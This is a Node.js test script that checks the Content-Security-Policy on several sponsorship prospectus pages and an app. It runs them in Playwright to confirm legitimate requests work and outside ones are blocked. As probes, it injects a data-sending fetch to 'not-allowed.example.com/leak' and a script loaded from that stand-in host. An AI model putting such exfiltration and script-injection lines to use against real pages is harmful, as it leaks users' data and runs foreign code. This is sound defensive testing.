/* The page safety list (Content-Security-Policy) on every prospectus and the app (CN-230, December 6, 2026).

     node tools/csp-check.js <sponsorship repo folder>

   Runs with the Playwright the Sponsorship Portal's checks install (sponsorship/tests), in GitHub before
   anything is published (.github/workflows/checks.yml). Fails if a built page:
     - has no <meta http-equiv="Content-Security-Policy">, or it isn't the first thing after <meta charset>
       (a policy only covers what comes after it);
     - lets code or data go anywhere (a bare *, 'unsafe-eval', no default-src, object-src, base-uri or form-action);
     - sends data (fetch) to a place the list doesn't name;
     - or, opened in a browser on practice data, has anything blocked by the list, or doesn't block a
       made-up outside address (so the list is really in force).
   The pages are served the way resources.mismo.org serves them; nothing reaches a real address. */
const fs = require('fs');
const path = require('path');
const http = require('http');

const PROS = path.resolve(__dirname, '..');
const PORTAL = path.resolve(process.argv[2] || path.join(PROS, '..', 'sponsorship'));

const PAGES = [['2027 Series and Winter', ''], ['Spring 2027', 'spring-2027/'], ['Fall 2027', 'fall-2027/'],
  ['Spring & Fall 2027', 'spring-fall-2027/'], ['MyMISMO app', 'app/']];

const results = [];
async function check(name, fn) {
  try { await fn(); results.push({ ok: true, name }); console.log('  ✓ ' + name); }
  catch (e) { results.push({ ok: false, name, why: e.message || String(e) }); console.log('  ✗ ' + name + '\n      ' + (e.message || e)); }
}
function expect(c, msg) { if (!c) throw new Error(msg); }

function policy(html) {
  const m = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(html);
  if (!m) return null;
  const d = {};
  m[1].split(';').map(s => s.trim()).filter(Boolean).forEach(s => { const p = s.split(/\s+/); d[p[0]] = p.slice(1); });
  return { at: m.index, d };
}

(async () => {
  console.log('\nPage safety list (CN-230)');
  const FLOW_HOSTS = {};
  for (const [name, dir] of PAGES) {
    const html = fs.readFileSync(path.join(PROS, dir, 'index.html'), 'utf8');
    await check(name + ': has a page safety list, first in <head>, that names every place it sends data', async () => {
      const p = policy(html);
      expect(p, dir + 'index.html has no page safety list: put the <meta http-equiv="Content-Security-Policy"> back in the template, straight after <meta charset>, and rebuild');
      const head = html.slice(0, p.at);
      expect(!/<script|<link|<style/i.test(head), 'the page safety list comes after a script, link or style; it must be straight after <meta charset>');
      for (const k of ['default-src', 'script-src', 'connect-src', 'object-src', 'base-uri', 'form-action'])
        expect(p.d[k], 'the page safety list has no ' + k);
      for (const k in p.d) {
        expect(!p.d[k].includes('*') && !p.d[k].includes('https:') && !p.d[k].includes('http:'), k + ' lets the page reach anywhere');
        expect(!p.d[k].includes("'unsafe-eval'"), k + " allows 'unsafe-eval'");
      }
      expect(p.d['object-src'].includes("'none'"), "object-src must be 'none'");
      const sends = [...html.matchAll(/https:\/\/([a-z0-9.-]+)(?::\d+)?\/powerautomate\//gi)].map(m => m[1]);
      expect(sends.length, 'found no flow address in the page (did the Intake/Availability addresses move?)');
      for (const h of sends) {
        expect(p.d['connect-src'].includes('https://' + h), 'the page sends data to ' + h + ' but connect-src does not name it');
        FLOW_HOSTS[h] = 1;
      }
    });
  }

  const { chromium } = require(require.resolve('playwright', { paths: [path.join(PORTAL, 'tests'), PROS] }));
  const ROOTS = { '/Sponsorship-Prospectus/': PROS + '/', '/sponsorship/': PORTAL + '/' };
  const server = http.createServer((req, res) => {
    let p = decodeURIComponent(req.url.split('?')[0]);
    if (p === '/assets/back.js') { res.writeHead(200, { 'Content-Type': 'text/javascript' }); return res.end('window.MismoBack = window.MismoBack || {pages:{}};'); }
    if (p.endsWith('/')) p += 'index.html';
    let f = null;
    for (const k in ROOTS) if (p.startsWith(k)) f = ROOTS[k] + p.slice(k.length);
    if (!f || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { res.writeHead(404); return res.end(); }
    const t = { '.js': 'text/javascript', '.json': 'application/json', '.html': 'text/html' }[path.extname(f)] || 'application/octet-stream';
    res.writeHead(200, { 'Content-Type': t + '; charset=utf-8' });
    fs.createReadStream(f).pipe(res);
  });
  await new Promise(r => server.listen(0, r));
  const ORIGIN = 'http://localhost:' + server.address().port;
  const browser = await chromium.launch();
  for (const [name, dir] of PAGES) {
    const ctx = await browser.newContext({ viewport: dir === 'app/' ? { width: 400, height: 860 } : { width: 1400, height: 900 } });
    await ctx.addInitScript(() => {
      window.__cspBlocked = [];
      document.addEventListener('securitypolicyviolation', e => window.__cspBlocked.push(e.violatedDirective + ' ' + (e.blockedURI || 'inline')));
    });
    // Nothing leaves this computer: outside requests the list allows are stopped here, after the list has had its say.
    await ctx.route(u => !u.href.startsWith(ORIGIN), r => r.abort());
    const page = await ctx.newPage();
    await check(name + ': on practice data, the list blocks nothing the page uses', async () => {
      await page.goto(ORIGIN + '/Sponsorship-Prospectus/' + dir + '?practice', { waitUntil: 'load' });
      await page.waitForTimeout(2500);
      const used = await page.evaluate(() => window.__cspBlocked.slice());
      expect(!used.length, 'the page safety list blocked: ' + used.join(', '));
    });
    // Without ?practice the page's own fetch is the real one (practice mode replaces it); the route above still stops
    // every outside request, so nothing reaches the flows.
    await check(name + ': as the public sees it, the flows are allowed and an outside address is blocked', async () => {
      await page.goto(ORIGIN + '/Sponsorship-Prospectus/' + dir, { waitUntil: 'load' });
      await page.waitForTimeout(2500);
      const used = await page.evaluate(() => window.__cspBlocked.slice());
      expect(!used.length, 'the page safety list blocked: ' + used.join(', '));
      await page.evaluate(hosts => Promise.all(hosts.map(h => fetch('https://' + h + '/powerautomate/csp-check', { method: 'POST', body: '{}' }).catch(() => 0))), Object.keys(FLOW_HOSTS));
      await page.waitForTimeout(300);
      const flows = await page.evaluate(() => window.__cspBlocked.slice());
      expect(!flows.length, 'the page safety list blocks sending to the flows: ' + flows.join(', '));
      await page.evaluate(() => fetch('https://not-allowed.example.com/leak', { method: 'POST', body: '{}' }).catch(() => 0));
      await page.evaluate(() => { const s = document.createElement('script'); s.src = 'https://not-allowed.example.com/x.js'; document.head.appendChild(s); });
      await page.waitForTimeout(500);
      const out = await page.evaluate(() => window.__cspBlocked.slice());
      expect(out.some(v => /^connect-src .*not-allowed/.test(v)), 'sending to an outside address was not blocked: the list is not in force (' + out.join(', ') + ')');
      expect(out.some(v => /^script-src\S* .*not-allowed/.test(v)), 'loading code from an outside address was not blocked: the list is not in force (' + out.join(', ') + ')');
    });
    await ctx.close();
  }
  await browser.close();
  server.close();

  const bad = results.filter(r => !r.ok);
  console.log('\n' + (results.length - bad.length) + ' passed, ' + bad.length + ' failed');
  process.exit(bad.length ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
